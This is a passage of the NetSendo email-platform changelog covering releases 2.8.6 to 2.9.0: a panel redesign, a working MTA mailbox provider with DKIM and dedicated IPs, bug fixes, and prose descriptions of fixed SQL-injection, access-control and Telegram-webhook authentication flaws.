- **Docker:** update as usual (`docker compose pull && docker compose up -d`). The migration adds the connector's four tables.
- **The AI connector is on after the update.** It answers at `/mcp`, `/oauth/*` and `/.well-known/oauth-*` and does nothing until someone signs in and approves an app. To turn it off, set `MCP_CONNECTOR_ENABLED=false` in `.env` and restart the containers. Cloud AI apps reach it only on an installation with a public HTTPS address.
- **Compressed assets, optional:** take the new `docker/nginx/default.conf` and restart the `webserver` container. Without it the panel works as before; with a proxy in front that speaks HTTP/1.0 to NetSendo's nginx, scripts and styles keep travelling uncompressed until the file is replaced or the proxy compresses them itself.
- **Custom image builds** need the two new steps in `docker/php/Dockerfile` (the MCP tools under `/opt/netsendo-mcp` and the `.gz` files of the built assets).

## [2.9.0] – New panel look, NetSendo MTA mailboxes, unsubscribing that never subscribes - 2026-11-11

**Release date:** 2026-11-11

The panel is being rebuilt page by page. This release covers the sign-in pages, the dashboard, messages, contacts and lists, statistics, the lists of forms, templates, automations and funnels, and most of the settings. The builders, CRM, Brain, the Marketplace pages and a few settings pages (products, licence, profile, the NetSendo MTA pages) still have the previous look and follow in later releases.

### Added

- **"Unsubscribe me from everything" on the preferences page**: one button, at the top, that unsubscribes the address from every list of the account, private lists too.
- **`[[unsubscribe_now]]`**, an unsubscribe link without the preferences page: it opens a page with one *Unsubscribe me* button that unsubscribes at once, with no confirmation email. In a message from one list it leaves that list, as it does in a message to several lists when the person is on one of them; otherwise it leaves every list, like the `List-Unsubscribe` header. Opening the link alone unsubscribes nobody, so mail scanners cannot. It is in the editor under *Inserts → Links*.
- **"NetSendo MTA" is a working mailbox provider (GOLD).** *Settings → Mailboxes → Add mailbox* offers NetSendo MTA (NMI) again, this time where it can send: on installations with `NMI_ENABLED=true`, while the MTA container answers. Instead of a server login you choose one of your **verified domains** (Deliverability) and, optionally, a **dedicated IP** from your pools. The sender address must be in that domain.
  - **The login is issued for you.** Saving the first NMI mailbox of a domain creates the domain's SMTP login to the MTA (48 random characters, stored encrypted, never sent to the browser) and writes it, as a SHA-256 hash, to the MTA's login file `storage/app/nmi-mta/auth.json`. The MTA reads the file from the shared `nmi-auth` volume through the new Haraka plugin `docker/haraka/plugins/netsendo_auth.js`, and reads it again whenever it changes, so new and rotated logins work without a restart. Removing a domain removes its login; `php artisan nmi:sync-mta-auth` (scheduled every ten minutes) rewrites the file from the database.
  - **The MTA relays only for logged-in sessions.** Its plugin list had no authentication at all and forwarded relayed mail to a server that does not exist (`queue/smtp_forward`), so it could not deliver anything. Now a session must log in with a domain's login, everything else is refused at `RCPT TO`, and relayed mail goes to Haraka's own outbound delivery. The placeholder login in `auth_flat_file.ini` is gone, and `log.ini` makes sessions and delivery attempts visible in `docker logs netsendo-mta`.
  - **Dedicated IP: the mail leaves from it.** A free IP is assigned to the mailbox's domain when you save, and its warming limit and counters apply to the mailbox. Every message tells the MTA which address to send from and which HELO name belongs to it (the IP's host name); the new Haraka plugin `docker/haraka/plugins/netsendo_outbound.js` binds the outbound connection to that address and removes the internal headers before delivery. The MTA can only send from an address it owns: in the default setup that is none of the server's addresses, so the override file `docker-compose.nmi-host.yml` runs the MTA on the server's network (listening only on the Docker network's gateway), and `NMI_BIND_MAP` covers providers that translate public addresses to private ones. The MTA reports the addresses it can send from, so the form says under the IP picker whether mail really leaves from the chosen IP, and *Test connection* says so too; mail for an address the MTA does not own still goes out, from the default address, with a warning in the MTA log. `NMI_HELO_HOST` sets the HELO name of mail without a dedicated IP. An IP with a mailbox cannot be deleted.
  - **DKIM for every NMI mailbox.** Saving an NMI mailbox creates a DKIM key for its domain. The form shows the TXT record with *Copy* and *Verify record*; mail is signed with the key once the record has been found in DNS, never before (a signature nobody can look up only fails at the receiver), and signing stops if the record disappears. Until then the key of the dedicated IP signs, when the IP has one for this domain. The headers the MTA removes are left out of the signature, so it still verifies at the receiver. The Deliverability check looks for these selectors first. Replacing a key needs GOLD; reading and verifying the record does not.
  - **GOLD**, in line with the rest of NMI: adding an NMI mailbox, switching a mailbox to NMI and changing its domain or IP need the licence; a mailbox set up earlier stays editable and keeps sending without it. On SILVER the provider button carries the GOLD badge and opens the upgrade dialog.
  - **The form says what is missing**: the MTA's status with a *Check again* link (the provider cannot be chosen while the MTA is down), a link to Deliverability when no domain is verified yet, and messages for an unverified domain, a sender address outside the domain, an IP of another domain, and a login file that cannot be written (nothing is saved then). *Test connection* on a mailbox whose domain was removed says so.
  - **Updating an installation that runs the MTA:** `docker compose --profile nmi up -d --build`. The migrations add `mailboxes.domain_configuration_id`, `mailboxes.dedicated_ip_id` and the `nmi_dkim_*` columns of `domain_configurations`. Details and troubleshooting: `docs/NMI.md`.
  - **What the server has to provide:** outbound port 25, which many cloud providers block (the MTA then accepts mail and cannot deliver it), and for dedicated IPs the addresses themselves, configured on the server with PTR records. Not every host can carry several addresses (a Google Cloud VM has one external address per network interface).
  - Covered by `tests/Feature/NmiMailboxTest.php`. Two of its tests run against a real MTA and a receiving mail server and are skipped in the normal suite: `docker/haraka/test/e2e.sh` starts both and checks login and acceptance, the source address, the HELO name, and that the DKIM signature verifies at the receiver.

- **Dedicated IPs: order them from Vultr and Linode, with instructions for every route (GOLD).** *Settings → Mail Infrastructure → Configure Providers* now explains, per provider and in the panel's language, how to connect and what the provider expects: where the API key is created and which permission it needs, that the NetSendo server has to be a server at that same company (an address cannot be used anywhere else), the provider's rule on outbound port 25, and what an address costs. A fourth card describes the manual route for any other company (Hetzner, OVH, your own data centre).
  - **Connecting checks the key.** The key is sent to the provider first and stored (encrypted) only when the provider accepts it; a refusal is shown with the provider's own reason instead of a silent failure.
  - **Ordering an address does the whole job the API can do.** *Provision IP* asks for the server NetSendo runs on (listed from your account; on Linode, servers with restricted outbound SMTP are marked) and for the host name of the new address. Vultr: an address is reserved in the server's region, attached to the server, and its reverse DNS set. Linode: an address is allocated to the Linode. If an address cannot be attached it is given back at once, so nothing is billed for an address that cannot be used.
  - **What the API cannot do is listed afterwards**, with your address and host name filled in: the A record, configuring the address on the server (Vultr: by hand; Linode: a reboot), setting reverse DNS once the A record resolves (Linode refuses it before), running the MTA on the server's network.
  - **Reverse DNS on the address's page.** It shows what the address should name and what it names now, *Check* looks it up (the record must name the host and the host must point back), and *Set reverse DNS* writes it at the provider for ordered addresses.
  - **Deleting an address gives it back to the provider first**, so it is no longer billed; if the provider refuses, the address stays with the reason and can be removed from NetSendo only. Addresses could not be deleted from the panel at all before.
  - **DigitalOcean is no longer offered.** Its Reserved IPs cannot send mail (SMTP ports are blocked on them and they cannot have reverse DNS, by DigitalOcean's own documentation); an address reserved by an earlier version is released when it is deleted.
  - Provider keys are connected per account in the panel; the unused `NMI_VULTR_*`, `NMI_LINODE_*` and `NMI_DO_*` variables are gone from `.env.example` and `config/nmi.php`.
  - The clients follow the providers' published API references and are covered by `tests/Feature/NmiIpProviderTest.php` with faked responses. No address was ordered from a real account while building this.

### Changed

- **The dashboard is rebuilt around three questions: does anything need my reaction, how is sending going, what should I do next.** It works in the light and the dark theme and on a phone.
  - **Needs attention.** One strip at the top replaces the licence badge, the setup bar and the CRON widget. It appears only when something is wrong (inactive licence, CRON that never ran or stopped, failed CRON runs, no mailbox, no AI integration, critical audit findings), and each item links to where it is fixed. CRON that last ran more than 15 minutes ago is now reported as stopped; before, the widget said "CRON active" as long as it had run once, ever.
  - **Period.** A 7 / 30 / 90 day switch (remembered in the browser) drives the figures and the chart. Each figure is compared with the same number of days before and has a trend line. The comparison used to be labelled "vs last week" while it compared calendar months, and the open and click rates had no comparison at all.
  - **Figures.** Rate changes are shown in percentage points. The subscriber tile says how many joined in the period and in the one before, instead of a percentage of new sign-ups printed under the total.
  - **Activity chart.** Sent mail as bars with unique opens, unique clicks and new subscribers as lines that can be switched on and off, one value per day of the chosen period, in the user's timezone.
  - **Brain.** One panel instead of three widgets: the plans and goal proposals that wait for a decision, with Approve and Reject on the spot, and a field to ask a question.
  - **Recent campaigns** is a table (lists, status, sent, open rate, click rate, date) placed next to **Scheduled**, a new list of the next broadcasts with their send time and recipient count, and the campaign health score.
  - **Create.** The six quick-action tiles became one "Create" button in the dashboard header.
  - The live clock is gone; today's date is under the greeting and the timezone is in the status line at the bottom, with the last CRON run, the queue length, the mailbox count and the version.
- **The rebuilt lists fit a phone without scrolling sideways.** Below 640 px the tables of messages, SMS campaigns, forms, funnels, automations, e-mail and SMS lists and the dashboard's recent campaigns keep the name, the status under it and the action menu; the other columns return on a wider screen, and the link that sat beside the menu (statistics, get the code, run history, edit) becomes its first entry. Page numbers shrink to the arrows and the current page; header buttons wrap under the title.
- **The message editor's action bar is two rows on a phone** (test, deliverability and schedule as icons beside "Save draft", then the main action across the width). It used to wrap into four rows that covered almost half of the screen. The sign-in pages give the brand strip the height of the logo on a phone, not a quarter of the screen.
- **On a phone the page title has its own row under the top-bar buttons** on every page; it used to be squeezed to a few letters. The account name and e-mail next to the avatar show from 1280 px up (they are still in the account menu).
- **The side menu has nine sections instead of thirteen entries with 71 links.** Messages, Contacts, Automation, CRM, NetSendo Brain, Sales, Analytics, Library and Settings, under the dashboard. Every page is still there, once.
  - Pages that were listed twice (subscribers, statistics, field management, API keys) are listed once.
  - "Add e-mail message", "Add SMS message" and "Add subscriber" left the menu: the menu leads to the lists, and each list has its own add button.
  - Settings are grouped into Account, Sending, Integrations and System. Marketplace moved to Integrations, the licence to Account. Webinars, products and the affiliate programme are under Sales; templates, inserts, media and brands under Library; global statistics, campaign statistics, the campaign auditor, tracked links and the activity log under Analytics.
  - The section that holds the current page opens by itself and the current page is scrolled into view. Collapsed, the menu is a rail of icons and each icon shows its pages in a panel beside it.
  - The menu is flat and dark in both themes, 256 px wide (was 288). Sub-pages have no icons; the decorative "AI" tags are gone, the GOLD badges stay.
- **The top bar is shorter.** The language switcher and the two-factor indicator moved into the account menu. On pages whose header holds a button (Messages, Subscribers) the button no longer runs into the search box at 1280 px, and on a phone the title and the buttons wrap instead of pushing the page wider than the screen.
- **The e-mail message list is rebuilt.**
  - Tabs above the list answer the first question, what kind of message: All, Drafts, Scheduled, Sent, Queues, each with its count.
  - Search and the list filter are always visible; group, tag and campaign are behind "Filters", which shows how many of them are set.
  - One row says what it used to take seven columns to say: subject with the ID, type and attachments under it; the lists and recipients (queues show sent, planned, queued, failed and missed); the status; and one date, the one that matters for the state (sent, sending or created).
  - The seven unlabelled icons at the end of a row became a "Statistics" link and a menu with named actions (edit, duplicate, send again, queue statistics, switch the queue on or off, delete).
  - Sortable columns show their direction; the page size moved to the foot of the list, next to "1–30 of 43".
- **The message editor is organised by the three questions of a campaign: what, to whom, when.** The "Settings" tab, which held recipients, exclusions, the mailbox, tags, the schedule and the timezone in one grid, is now two tabs.
  - **Content**: subject, preheader, the editor, the plain-text version, attachments and translations, with the template, AI, inserts and preview tools beside them. The subject is the first field.
  - **Audience**: the estimated number of recipients on top, then two columns, "Send to" (lists, narrowing by custom fields, CRM contacts) and "Do not send to" (excluded lists with their own narrowing, excluded CRM contacts).
  - **Delivery**: "When" (one-off or queue, the schedule or the queue day and hour, the timezone) and "Sender and tracking" (mailbox, campaign tags, click and open tracking, tracked links). The message type moved here from the top of Content, next to the schedule it decides.
  - A missing recipient list opens Audience, "Schedule" opens Delivery; errors from the server open the tab of their field.
- **The message editor and the SMS editor keep their actions in reach.** In the e-mail editor Test, Check deliverability, Save draft, Schedule and Send are a bar stuck to the bottom of the window: the form is two screens long and they used to be at its end. The tabs lost their emoji, text fields and menus have a visible border again, the tick boxes and radio buttons take the panel's accent, the AI button is the same indigo as every other primary button, and messages from the editor appear above the action bar. What the editors do is unchanged.
- **Message statistics are rebuilt.** The four key figures sit in one strip; the funnel (sent, unique opens, unique clicks, each as a share of what was sent) is drawn as three bars and replaces the two charts that showed the same numbers; the queue is one bar in five parts with its counts and the "send again to failed" button; recipients, opens and clicks are tables with a visible sort direction, the same paging as the lists, and the bulk "add to list" bar right above the rows. A failed "send again" is reported on the page, not in a browser alert.
- **The subscriber list is rebuilt on the same pattern.** Status tabs (everyone, active, inactive, bounced, unsubscribed) replace the status menu; search, list type, list and the column settings sit in one row; the status is a labelled pill; the four icons at the end of a row became a menu of named actions (card, edit, add to CRM, delete); ticked rows are highlighted and the bulk actions appear right above the table. Column choice and order, the page size and every bulk action work as before.
- **"E-mail lists" and "SMS lists" are one page in two flavours.** A table by default (name with description, visibility, group and tags, subscribers, created), cards as the other view; the choice is remembered. The subscriber count leads to the subscribers of that list, the five icons of a row are a menu of named actions, and the page size can be chosen (it was fixed at 12). "Clear filters" also clears the visibility filter, which it used to leave set.
- **The SMS campaign list follows the e-mail list**: the same tabs with counts, one row per campaign with the text people will receive under its name, a menu of named actions, and a page size the reader chooses (it was fixed at 10).
- **The lists of forms, funnels, automations and templates are rebuilt on the pattern of the other lists.**
  - **Forms, funnels, automations**: status tabs with counts, search and one filter in a row, a table with the status as a labelled pill, one visible link per row (get the code, statistics, run history) and a menu of named actions in place of rows of unlabelled icons. The page size is the reader's choice (it was fixed at 15 or 20).
  - **Automations**: on/off is a switch in the row; the trigger names are translated into English, German and Spanish (they were Polish in every language) and lost their pictograms; the row shows when the automation last ran. "Restore defaults" moved into a menu next to "New automation".
  - **Templates**: the gallery keeps its previews, now drawn to the width of the card whatever the screen; categories are chips with a colour dot; search works as you type (it waited for Enter); the starter templates sit under your own and can be folded away, which the browser remembers.
  - Deleting asks in a dialog that names the thing being deleted, in place of the browser's own prompt; duplicating no longer asks, the copy simply opens.
- **Mailboxes are rebuilt.** The cards became a table: the mailbox with its sender address and service, the connection status (a failed test shows the server's answer one click away), the domain's reputation, what the mailbox sends, today's count against the daily limit, an on/off switch and a menu of named actions (test the connection, check the reputation, set as default, delete) in place of four unlabelled icons.
  - **The settings dialog is cut into sections**: Sending, Bounces, Replies and Headers. It was one narrow column about nine screens long. The dialog is wider, its Save and Cancel stay in view, and a refused save opens the section with the first refused field and says so next to the buttons.
  - Results of actions taken inside the dialog (connection tests, a copied webhook address, a new token) are shown in its footer.
- **SMS providers and AI integrations follow the mailbox page.** Both are a table: the connection or the service, its status (with the date of the last test, or the server's answer when the test failed), an on/off switch and a menu of named actions. Their settings dialogs keep Save and Cancel in view, list every reason of a refused save above the buttons and show the result of an action in their footer.
  - **SMS providers**: today's count against the daily limit is always shown; the service of an existing connection can no longer be switched in the dialog (the choice was offered, but the server never saved it and the form dropped the logins).
  - **AI integrations**: all six services are listed whether set up or not, with "Configure" on those that are not; the default model is in the list; the page where each service hands out its API keys is linked under the key field. Saving, deleting and switching an integration now say that they happened.
- **Users and API keys are rebuilt on the same pattern.**
  - **Users**: one row per team member with the lists they may open (and where they may edit), a "Permissions" button and a menu; invitations nobody has accepted yet sit in a list below. When adding a member, each list can be given "view" or "view and edit" straight away (it was "view" only, to be changed afterwards). Removing a member and withdrawing an invitation ask in a dialog that names the person, in place of the browser's own prompt, and every action says that it happened.
  - **API keys**: the list shows what a key may do in words ("Full access", or the first permissions and how many more), not a row of sixteen tags. The permission list in the dialogs has "Select all" / "Clear all". The new key is shown in a dialog of its own with Show, Copy and a reminder that it will not be shown again. Errors while creating a key appear in the dialog, in place of browser alerts.
- **CRON settings, the name database and backups are rebuilt.**
  - **CRON settings**: the sending status sits in the header as a labelled pill; the four sections are plain tabs; the weekly schedule is one row per day with its hours and the three presets; the last 24 hours are a strip of figures; the run history is a table with a status pill per run; the commands in the installation guide are quiet blocks that follow the theme, and the webhook address and token have Copy and Show buttons that say when something was copied.
  - **Name database**: figures on top, then one list with search, three filters, "Clear filters" and a page size the reader chooses (it was fixed at 50); the built-in names are read-only, one's own have a menu. Gender matching and the explanation of the grammar syntax are panels below the list. Adding, importing, the matching preview and its result use the shared dialogs.
  - **Backups**: the running operation and the result of the last one are a notice above the list; each backup has Download and a menu with Restore and Delete; the dialogs name the file they are about.
- **The Stripe, Polar and Tpay settings and the WooCommerce shops are rebuilt.**
  - **Payment settings**: whether the service is set up is a labelled pill in the header, with one line on what to do next. Keys and secrets are fields that hide what is typed and have a Show button; the webhook address has a Copy button that says "Copied"; the answer of "Test connection" is a notice in the form. Saving says that it happened (Polar and Tpay showed nothing).
  - **Stripe**: the two ways to connect are tabs. Connecting through Stripe Connect is four numbered steps in the order they have to be done; disconnecting asks in a dialog that names the account.
  - **WooCommerce**: the shops are a table (name, address, currency and version, connection status, plugin version with a note when an update is due) with a menu of named actions in place of five unlabelled icons. Messages from the server (shop added, updated, deleted, and above all why a save was refused) are shown; they used to be sent to the browser and never displayed.
- **The pixel, updates, telemetry and Google integration pages are rebuilt.**
  - **NetSendo Pixel**: four figures on top; live visitors as a plain list (page, device and browser, how long ago) next to a seven-day chart with the count over every bar; the embed code and every example in the events guide are blocks with a Copy button that says "Copied".
  - **Updates**: whether the installation is current is a pill in the header; each release is a panel with its size, date and notes; the update commands are blocks to copy, and the "specific version" example names the newest version instead of 1.1.0.
  - **Telemetry**: the opt-in is one switch in a framed row with its state in words; the installation id, the last report and the exact report that would be sent are below.
  - **Google integration**: connections are a list with their state and a "Connect with Google" button; the redirect address has a Copy button; deleting asks in a dialog that names the connection, in place of the browser's own prompt.
- **Calendly settings rebuilt.** The page was English in every language; it is now translated (pl, en, de, es). Each connected account is a panel with its event types and recent bookings; what a booking does (CRM, lists and tags, exceptions per event type, automations) is one dialog with tabs. An account whose authorisation at Calendly was never finished is shown as such, with the way out, instead of as an inactive account with buttons that could only fail.
- **Zoom and Google Calendar settings rebuilt.** The Zoom page was English in every language; it is now translated (pl, en, de, es), shows the connected account with the permissions it was granted, and asks before disconnecting in the panel's own dialog. The Google Calendar page is laid out as panels (connection and sync, bulk sync, push notifications, task colours, the OAuth redirect address) and works in the light theme and on a phone.
- **Buttons, text fields and dialogs share one look.** The primary button is the indigo of the rest of the panel (it was dark grey in capitals), text fields have a visible border again (the colour classes alone drew none since Tailwind 4), dialogs have the panel's rounded card.
- **The sign-in screens are rebuilt**: sign in, first administrator, forgotten and new password, password confirmation, e-mail verification, two-factor code and team invitation.
  - Two panes: the brand on a dark ground, and the form in the visitor's theme, light or dark. On a phone the brand pane is a strip with the logo.
  - Behind the brand pane messages leave one bright point ("your own server") in arcs and land on recipients, who light up. It is drawn on a canvas by the page itself (no library, nothing loaded from another host), stands still for visitors who ask for reduced motion and pauses in a background tab.
  - On an installation without any account the sign-in page says so and offers to create the administrator account, in place of a dialog that covered a form nobody could use yet.
  - Password fields can show what was typed. Errors are tied to their fields for screen readers.
  - The invitation page is translated (it was Polish in every language).

### Fixed

- **Unsubscribe links that lead to the preferences page work again on a sleeping NetSendo Cloud instance.** A sleeping instance (`NETSENDO_DORMANT=true`) let only `/unsubscribe/...` through, but `[[unsubscribe]]` in a message sent to several lists, and `[[manage]]`, lead to `/preferences/{subscriber}`, which answered 503 "instance asleep". So people could not unsubscribe with those links, although unsubscribe links in messages sent before are meant to keep working. Now a validly signed preferences link on a sleeping instance shows the unsubscribe page; its button sends the RFC 8058 one-click request to the subscriber's account-wide unsubscribe link and removes them from every list, with no email sent. An unsigned or altered link gets the "This link is not valid" page (403). Saving preferences, confirming changes and the data deletion request stay asleep.
- **Saving the preferences page could subscribe a person to every public list.** `[[unsubscribe]]` in a message to several lists, and `[[manage]]`, open the preferences page. It listed every public list of the account (new lists are public by default) and applied the selection as soon as the link of its confirmation email was opened. On one instance three people who clicked "unsubscribe" were put on all 40 lists within about a minute: the autoresponders of those lists started, and the owner got about 40 "New subscriber" notifications per person. An empty selection was not the cause (it unsubscribes from every list on the page): the form came back with every box ticked and its confirmation link was opened at once, which is how the link scanners of some mail providers behave. Now:
  - The page lists only the public lists the person is on or has left. Lists they never joined are not offered, and a form that names them changes nothing.
  - Unticking a list unsubscribes at once, with no confirmation email, and drops what was still planned for the person on that list.
  - Going back to a list the person left still needs the confirmation email, but its link opens a page with a *Confirm* button. Opening the link alone changes nothing.
  - Confirmation links emailed before this version still work and follow the same rules: they never add a list the person was not on.
- **The preferences page speaks the subscriber's language.** It was English only. It now uses the contact's *Language*, else the panel language of the account, else the browser's: Polish, English, German or Spanish. The pages shown after saving are the account's *System pages* and keep their own text.
- **After signing in, the page could stay on the login form under an empty dialog.** A tab left open after the session expired keeps polling (Brain monitor, notifications, meeting reminders); Laravel remembered the last of those addresses as "where the user was going", and the next sign-in was sent to a JSON endpoint. Only a page load or an Inertia visit sets that address now.
- **The e-mail message list showed SMS messages too**, with an "edit" link into the e-mail editor. It lists e-mail only; SMS messages are on their own list.
- **Opening the message list without any filter put `sort=function sort() { [native code] }` in the address** after the first filter change: the empty filter set arrived as a JSON list, and a list has a `sort` of its own. The list then fell back to another order than the one shown.
- **Page 2 of a filtered automation list forgot the filter**, and the list never showed which automations are the built-in ones (the "Default" badge depended on a field the page did not get).
- **"Restore defaults" promised to reset the existing default automations to factory settings.** It never did: it adds the ones that are missing and switches them on. The dialog now says that, and when nothing is missing the page says so (the answer was sent to the browser but never shown).
- **A funnel that cannot be started said nothing.** Activating a funnel with a gap in it (no steps, no trigger list) is refused by the server; the list now shows the reason.
- **On a phone the message, SMS and subscriber lists were wider than the screen**: the whole page slid sideways and mobile browsers zoomed out to fit it. The cause was the screen-reader-only "Actions" column heading, which escaped the scrolling frame of its table; the same heading sits in every rebuilt table and is now kept inside. On the subscriber list the three header buttons and a long row of page numbers also ran past the edge.
- **Switching a mailbox off or on from the list deleted its custom SMTP headers.** The switch saves the mailbox without the headers in the request, and a request without them cleared them. What a request does not mention now stays as it was.
- **The daily limit of an SMS provider could not be removed, and its sender name or number could not be cleared.** An emptied field was treated like a field that was not sent, and the old value stayed.
- **A team member's last list could not be taken away.** Saving their permissions with no list ticked was refused (the set of lists was required to be non-empty), and the page showed nothing, so the member silently kept the access.
- **Two API permissions were shown by their internal names** (`lists:write`, `notifications:write`): they had no label in any language.
- **In the CRON schedule the end of a full day was an empty time field.** A day that sends around the clock ends at 24:00, which a time field cannot show; it now reads 23:59 and stays "until midnight" unless it is changed.
- The name import button read `common.importing` while a file was being sent (the text did not exist).
- **A WooCommerce shop that could not be saved closed its dialog without a word.** When the shop did not answer or its address was already taken, the dialog closed, the entries were gone and no reason was shown. The dialog now stays open with the reason next to its buttons.
- **The Updates page was written for the dark theme only.** In the light theme its title was white on the light page, and the release notes were light grey on a half-transparent grey card. It now follows the theme.
- Calendly: lists and tags chosen for a single event type were never used. They were looked up by the event type's address with dot notation, which split the address into pieces, so every booking got the default lists; an event type switched back to the defaults also kept its own lists. On an account that had no exceptions yet, the ones added in the dialog were not saved at all.
- Calendly: a refused refresh of event types or webhook check showed "success" next to the error, and cancelling the settings dialog left the unsaved changes in it.
- After switching the language, dates and "x hours ago" texts stayed in the previous language until the page was reloaded (the date helpers read the language of the page that was open before the switch). The language now changes before the page is rebuilt, and follows what the server answers with.
- A failed save on the Google Calendar settings page showed a missing translation key instead of an error message.
- The password confirmation label on the "new password" page showed nothing (it pointed at a group of texts, not a text).

- **NetSendo Mail Infrastructure could not be set up at all.** Found while finishing the NetSendo MTA provider:
  - The dashboard (*Settings → Mail Infrastructure*) showed the "setup required" banner whatever `NMI_ENABLED` said: it read a configuration key that never existed.
  - Adding an IP address to a pool by hand failed: the IP version was saved as `4`/`6` into a column that accepts `ipv4`/`ipv6`, and the response divided by zero on an IP that had not sent yet. The same value was written when an IP was provisioned at Vultr or DigitalOcean.
  - Ordering an address from a provider reserved a paid address and left it unusable: nothing attached it to the server or set its reverse DNS, Linode was not implemented, and deleting an address never released it at the provider.
  - *Start warming* was never offered: the address's page looked for a status no address ever has.
  - An address that had been deleted could not be added again (the removed record still held its place in a unique index).
  - Several buttons on the Mail Infrastructure pages showed raw keys while busy (`common.connect`, `common.adding`, `common.creating`, `common.checking`, `common.generating`, `common.starting`).
  - *Generate DKIM* on an IP ended in a server error: the key was generated with a library NetSendo never shipped. Keys are now generated with PHP's OpenSSL extension (`NMI_DKIM_KEY_SIZE` is honoured). It also needed the IP to be assigned to a domain, which nothing did; saving an NMI mailbox with the IP does.

- **A mailbox with the "NetSendo MTA" provider could never be saved.** *Settings → Mailboxes → Add mailbox* offered NetSendo MTA (NMI) next to SMTP, SendGrid and Gmail, but the server accepts only those three, and an NMI mailbox could not send anyway: a mailbox has no link to a domain or a dedicated IP, and nothing issues the domain's NMI SMTP login. Saving always failed, and the modal showed only a toast with the raw key `common.notifications.error`. The form now offers only the three providers it can save (`Mailbox::PANEL_PROVIDERS`). Use SMTP for your own mail server.
- **The mailbox form says why a save failed.** Errors of fields without a message of their own (server login details, custom headers, limits) were not shown anywhere, and the ones that were sat at the top of a long, scrolled modal. All validation messages are now listed above the *Save* button, with readable field names ("server login details" instead of "credentials"; en, pl, de, es). A custom header row left empty is skipped instead of failing the save, and errors of a previous attempt no longer show when the form is opened again.
- **Error toasts show text instead of `common.notifications.error`** on the Mailboxes, AI integrations, Custom fields, SMS providers and External pages settings: the key never existed. They now say "An error occurred. Please try again." (or "Error: " followed by the reason), and a failed mailbox save says "Please check your input and try again." Disconnecting Gmail showed `mailboxes.notifications.disconnected` for the same reason.
- **`netsendo:check-updates failed with exit code [1]` every hour.** The sidebar asked the GitHub API for releases on every page view and the scheduler once an hour. GitHub allows 60 requests an hour per IP address without a token, so on a server shared by many installations the limit ran out: the command failed with an error in the log, and the update notice could not load. The release list is now fetched once and cached for 12 to 18 hours (different for every fetch, so installations drift apart), shared by the sidebar, the *Updates* page and the scheduled command, and a failed request pauses further attempts (until GitHub's reset after hitting the rate limit, 3 hours otherwise). The cache holds the release list, not the result, so the status is right straight after an update. GitHub being out of reach is no longer an error: the command prints a warning, logs one, and exits 0. The refresh buttons still ask GitHub at once (`UpdateCheckService`).
  - Covered by `tests/Feature/MailboxFormTest.php` and `tests/Feature/UpdateCheckTest.php`.

### Security

- **The sort direction of the e-mail and the SMS message list went into SQL as the request wrote it** (`?sort=effective_date&direction=…` was pasted into `ORDER BY`). A signed-in user, a team member included, could run their own SQL through it. The direction is now one of two literals, `asc` or `desc`.

- **SMS campaigns were open to every account of the installation.** The SMS pages read campaigns without asking whose they are: a team member could list, open, change and delete the administrator's campaigns, and pick any contact list of the installation for their own. A campaign now belongs to the account that wrote it, as an e-mail message does, and the list choice is limited to the lists the account may use (its own and the ones shared with it). An administrator no longer sees team members' SMS campaigns on the list, as with their e-mail messages.

### API

- `GET /api/dashboard/stats` takes `period=7|30|90` (default 30; it used to be the current calendar month) and also returns `period`, `previous` values for every figure, `queue_pending`, `scheduled`, and one `activity_chart` row per day with `date`, `emails`, `subscribers`, `opens` and `clicks`. `recent_campaigns` carries `channel`, `lists`, `sent`, `open_rate` and `click_rate`; its `opens` and `clicks` now count each recipient once.

### Performance

- The list pages counted the active subscribers of every row with a query of its own, although the page had already counted them all in one. The second count is gone.
- `cron_job_logs` has an index on `started_at`. The dashboard sums sent mail by day, and without it every sum read the whole table, which grows by several thousand rows a day.

### Upgrading

- **Docker:** update as usual (`docker compose pull && docker compose up -d`). The database migrations run when the containers start.
- **Installations that run the NetSendo MTA (`--profile nmi`):** take the new `docker-compose.yml` (it adds the `nmi-auth` volume and the MTA's plugins) and rebuild the MTA image: `docker compose --profile nmi up -d --build`. Installations that do not use the MTA need no change to their compose file.
- **Message templates:** `[[unsubscribe]]` and `[[manage]]` keep working as before. `[[unsubscribe_now]]` is new and optional.

## [2.8.7] – Installations on Podman update again - 2026-11-10

**Release date:** 2026-11-10

### Fixed

- **Installations running on Podman could not update since 2.8.0.** The `reverb` ports line in `docker-compose.yml` used a nested default, `${REVERB_HOST_PORT:-${REVERB_PORT:-8085}}`. Docker Compose expands it, but podman-compose does not: `podman-compose up -d` stopped with "invalid port format", the update was rolled back, and the installation stayed on 2.7.x, without the security fixes of 2.8.5 and 2.8.6. The default is now one level deep, `${REVERB_HOST_PORT:-8085}`. Docker installations publish Reverb exactly as before (`0.0.0.0:8085`), and `REVERB_HOST_PORT` and `REVERB_BIND_ADDRESS` work on both.
  - If you changed Reverb's host port with `REVERB_PORT`, set `REVERB_HOST_PORT` instead, as *Port 8085 Already in Use* in `DOCKER_INSTALL.md` describes. `REVERB_PORT` must stay 8085, because the app reaches Reverb on that port inside the network.

## [2.8.6] – Brain's Telegram bot accepts only Telegram's updates - 2026-11-09

**Release date:** 2026-11-09

### Security

- **The Telegram webhook accepts only updates from Telegram.** `POST /api/telegram/webhook` is public and took any JSON as an update from Telegram. Anyone who knew the Telegram chat ID of a linked account could send messages and commands as that chat (`/mode autonomous`, `/knowledge`, `/disconnect`, chat requests to Brain), and press its approval buttons. NetSendo now gives Telegram a secret token in `setWebhook` (an HMAC of the bot token with the `APP_KEY`), and the webhook refuses with 403 every update that does not carry it in `X-Telegram-Bot-Api-Secret-Token`. A linked chat must come through the bot of its own account, so the owner of one bot cannot use its token for the chat of another account. A chat that is not linked yet (`/start`, `/connect`) may come through any bot configured on the instance. Reported by [realtasty](https://github.com/realtasty).
- **A Telegram approval button decides only a plan of its own account.** The *Approve* and *Reject* buttons found the approval by its number alone, so a chat could reject (cancel) or approve another account's plan. A button now decides only a plan of the account linked to the chat that is still waiting for a decision; any other answers "This plan is no longer waiting for your approval". Pressing *Approve* twice no longer queues the plan twice.
- **The shared Telegram bot can no longer be pointed elsewhere by one account.** *Setup Webhook* sent Telegram whatever address the request gave, so any account using the bot from `TELEGRAM_BOT_TOKEN` could move its webhook to a server of its own and receive the updates of every other account. The shared bot's webhook now always points at `APP_URL/api/telegram/webhook`. An account's own bot still goes where its owner says.

### Upgrading

- Bots whose webhook points at this instance get the secret token within five minutes of the update, from the scheduler (`brain:secure-telegram-webhooks`). Telegram keeps the updates it sends in the meantime and retries them. If the scheduler does not run, click *Brain → Settings → Telegram → Setup Webhook* (or run `php artisan brain:secure-telegram-webhooks`). A webhook set to an address on another host (not the `APP_URL` host) is left as it is: set it again from the panel.
